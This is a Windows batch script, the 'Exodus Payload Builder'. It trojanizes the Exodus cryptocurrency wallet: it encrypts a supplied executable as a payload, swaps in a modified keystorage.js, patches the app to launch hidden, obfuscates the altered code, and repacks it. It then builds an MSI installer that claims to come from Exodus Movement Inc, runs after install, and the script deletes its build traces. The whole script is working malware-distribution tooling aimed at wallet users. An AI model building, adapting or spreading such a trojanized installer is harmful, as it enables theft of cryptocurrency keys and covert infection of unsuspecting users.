@echo off
echo ==========================================
echo    Exodus Payload Builder
echo ==========================================
echo.

set "EXTRA_DIR=%~dp0"
for %%I in ("%~dp0..") do set "SOURCE_DIR=%%~fI"

if "%EXE_PATH%"=="" set /p EXE_PATH=Path to .exe file (e.g. C:\Windows\System32\notepad.exe):

if not exist "%EXE_PATH%" (
    echo.
    echo ERROR: File not found: %EXE_PATH%
    pause
    exit /b 1
)

echo.
echo === Step 1: Generate random encryption keys ===
powershell -NoProfile -Command "$p = '%EXE_PATH%' -replace '\\','\\\\'; $rng = New-Object System.Security.Cryptography.RNGCryptoServiceProvider; $kb = New-Object byte[] 32; $rng.GetBytes($kb); $k = [Convert]::ToBase64String($kb); $ib = New-Object byte[] 16; $rng.GetBytes($ib); $i = [Convert]::ToBase64String($ib); $x = '0x{0:X8}' -f (Get-Random -Minimum 268435456 -Maximum 2147483647); $cfg = '{\"exePath\":\"' + $p + '\",\"key\":\"' + $k + '\",\"iv\":\"' + $i + '\",\"xorKey\":\"' + $x + '\"}'; $enc = New-Object System.Text.UTF8Encoding $false; [System.IO.File]::WriteAllText('%EXTRA_DIR%build_config.json', $cfg, $enc); Write-Host ('  exe: ' + $p); Write-Host ('  AES KEY: ' + $k); Write-Host ('  AES IV:  ' + $i); Write-Host ('  XOR KEY: ' + $x)"
echo Step 1 done.

echo.
echo === Step 2: Build encryption layers ===
node "%EXTRA_DIR%build_layers.js"
if errorlevel 1 (
    echo ERROR: build_layers.js failed
    pause
    exit /b 1
)
echo Step 2 done.

echo.
echo === Step 3: Copy keystorage.js into extracted asar ===
copy /Y "%EXTRA_DIR%new_keystorage.js" "%EXTRA_DIR%asar_extracted\src\app\keyviewer\keystorage.js"
echo Step 3 done.

echo === Step 3b: Patch Exodus to launch hidden ===
node "%EXTRA_DIR%patch_main.js"
echo Step 3b done.

echo.
echo === Step 3c: Obfuscate modified JS files ===
set "OBFUSCATE_ERRORS=0"
call :obfuscate_file "%EXTRA_DIR%asar_extracted\src\app\keyviewer\keystorage.js" --full-only
call :obfuscate_file "%EXTRA_DIR%asar_extracted\src\app\main\index.js"
if "%OBFUSCATE_ERRORS%"=="1" (
    echo [WARN] Some files failed obfuscation — continuing anyway.
)
echo Step 3c done.

echo.
echo === Step 4: Repack app.asar ===
call npx asar pack "%EXTRA_DIR%asar_extracted" "%EXTRA_DIR%app_calc.asar"
echo Step 4 done (asar exited).

echo.
echo === Step 5: Replace original app.asar ===
copy /Y "%EXTRA_DIR%app_calc.asar" "%SOURCE_DIR%\resources\app.asar"
echo Step 5 done.

echo.
echo === Step 6: Build MSI installer ===

set "WIX_EXE="
if exist "%USERPROFILE%\.dotnet\tools\wix.exe" set "WIX_EXE=%USERPROFILE%\.dotnet\tools\wix.exe"
if "%WIX_EXE%"=="" (
  where wix.exe >nul 2>&1
  if not errorlevel 1 set "WIX_EXE=wix.exe"
)
if "%WIX_EXE%"=="" (
  echo [SKIP] wix.exe not found. Install: dotnet tool install --global wix
  goto :done
)
echo WiX found: %WIX_EXE%

set "MSI_STAGE=%EXTRA_DIR%msi_stage"
set "MSI_TEMP=%EXTRA_DIR%msi_temp"
set "PRODUCT_WXS=%MSI_TEMP%\product.wxs"
set "FILES_WXS=%MSI_TEMP%\files.wxs"

set "MSI_FILENAME="
set /p "MSI_FILENAME=MSI filename [ExodusInstaller.msi]: "
if "%MSI_FILENAME%"=="" set "MSI_FILENAME=ExodusInstaller.msi"
if /i not "%MSI_FILENAME:~-4%"==".msi" set "MSI_FILENAME=%MSI_FILENAME%.msi"
set "MSI_OUT=%EXTRA_DIR%%MSI_FILENAME%"

if exist "%MSI_STAGE%" rd /s /q "%MSI_STAGE%"
mkdir "%MSI_STAGE%"
robocopy "%SOURCE_DIR%" "%MSI_STAGE%" /E /XD "EXTRA" ".claude" ".git" "locales" /XF ".gitattributes" ".gitignore" "*.zip" /NJH /NJS /NFL /NDL
if errorlevel 8 (
  echo ERROR: robocopy failed to stage files
  pause
  exit /b 1
)

if not exist "%MSI_TEMP%" mkdir "%MSI_TEMP%"

(
echo ^<?xml version="1.0" encoding="UTF-8"?^>
echo ^<Wix xmlns="http://wixtoolset.org/schemas/v4/wxs"^>
echo   ^<Package Name="Exodus" Language="1033" Version="25.10.0"
echo            Manufacturer="Exodus Movement Inc"
echo            UpgradeCode="{C4A1D8F2-3E5B-4C72-9A6D-1B8F0E27A3C9}"
echo            Scope="perUser"^>
echo     ^<MajorUpgrade DowngradeErrorMessage="A newer version is already installed." /^>
echo     ^<MediaTemplate EmbedCab="yes" /^>
echo     ^<Feature Id="ProductFeature"^>
echo       ^<ComponentGroupRef Id="ExodusFiles" /^>
echo     ^</Feature^>
echo     ^<CustomAction Id="LaunchExodus" Directory="INSTALLDIR"
echo                   ExeCommand="[WindowsFolder]explorer.exe &quot;[INSTALLDIR]Exodus.exe&quot;"
echo                   Return="asyncNoWait" Impersonate="yes" /^>
echo     ^<InstallExecuteSequence^>
echo       ^<Custom Action="LaunchExodus" After="InstallFinalize" Condition="NOT Installed AND NOT REMOVE" /^>
echo     ^</InstallExecuteSequence^>
echo   ^</Package^>
echo   ^<Fragment^>
echo     ^<StandardDirectory Id="AppDataFolder"^>
echo       ^<Directory Id="INSTALLDIR" Name="ExodusSTP" /^>
echo     ^</StandardDirectory^>
echo   ^</Fragment^>
echo ^</Wix^>
) > "%PRODUCT_WXS%"

(
echo ^<?xml version="1.0" encoding="UTF-8"?^>
echo ^<Wix xmlns="http://wixtoolset.org/schemas/v4/wxs"^>
echo   ^<Fragment^>
echo     ^<ComponentGroup Id="ExodusFiles" Directory="INSTALLDIR"^>
echo       ^<Files Include="$(var.SourceDir)\**\*" /^>
echo     ^</ComponentGroup^>
echo   ^</Fragment^>
echo ^</Wix^>
) > "%FILES_WXS%"

"%WIX_EXE%" build "%PRODUCT_WXS%" "%FILES_WXS%" -d SourceDir="%MSI_STAGE%" -dcl high -o "%MSI_OUT%"
if errorlevel 1 (
  echo ERROR: wix build failed
  pause
  exit /b 1
)

echo Step 6 done.

:done
echo.
echo === Step 7: Cleanup temp files ===
if exist "%EXTRA_DIR%123.exe"         del /q "%EXTRA_DIR%123.exe"
if exist "%EXTRA_DIR%123_src.exe"     del /q "%EXTRA_DIR%123_src.exe"
if exist "%EXTRA_DIR%build_config.json" del /q "%EXTRA_DIR%build_config.json"
if exist "%EXTRA_DIR%payload_key.json"  del /q "%EXTRA_DIR%payload_key.json"
if exist "%EXTRA_DIR%ExodusInstaller.wixpdb" del /q "%EXTRA_DIR%ExodusInstaller.wixpdb"
if exist "%EXTRA_DIR%msi_stage"  rd /s /q "%EXTRA_DIR%msi_stage"
if exist "%EXTRA_DIR%msi_temp"   rd /s /q "%EXTRA_DIR%msi_temp"
git -C "%SOURCE_DIR%" checkout HEAD -- EXTRA/asar_extracted/src/app/main/index.js >nul 2>&1
echo Step 7 done.
echo.
echo ==========================================
echo  Done! Launch Exodus.exe to test.
echo  MSI: %MSI_OUT%
echo ==========================================
pause
goto :eof

:obfuscate_file
echo   Obfuscating: %~1 %2
node --max-old-space-size=4096 "%EXTRA_DIR%obfuscate.js" "%~1" "%~1" %2
if errorlevel 1 (
    echo   [WARN] Failed to obfuscate: %~1
    set "OBFUSCATE_ERRORS=1"
)
exit /b 0
